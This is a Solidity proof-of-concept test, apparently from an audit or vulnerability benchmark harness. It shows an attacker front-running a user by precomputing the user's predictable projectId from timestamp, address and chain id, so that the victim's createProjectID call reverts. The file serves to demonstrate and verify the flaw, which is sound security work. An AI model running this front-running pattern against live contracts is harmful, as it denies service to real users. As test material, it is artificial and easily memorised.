// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        address victim2 = address(0xDEAD);
        _attacker(attacker);
        _victim(victim);

        // Before: a legitimate user creates a project successfully
        vm.prank(victim2);
        bool okBefore = _probe("projectIdCreation", address(blueprint), abi.encodeCall(blueprint.createProjectID, ()));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs victim by claiming victim's predictable projectId
        bytes32 victimProjectId = keccak256(abi.encodePacked(block.timestamp, victim, block.chainid));
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(victimProjectId, "proposal", "url");

        // After: victim's createProjectID reverts because projectId already exists
        vm.prank(victim);
        bool okAfter = _probe("projectIdCreation", address(blueprint), abi.encodeCall(blueprint.createProjectID, ()));
        assertFalse(okAfter, "after probe should fail");
    }
}
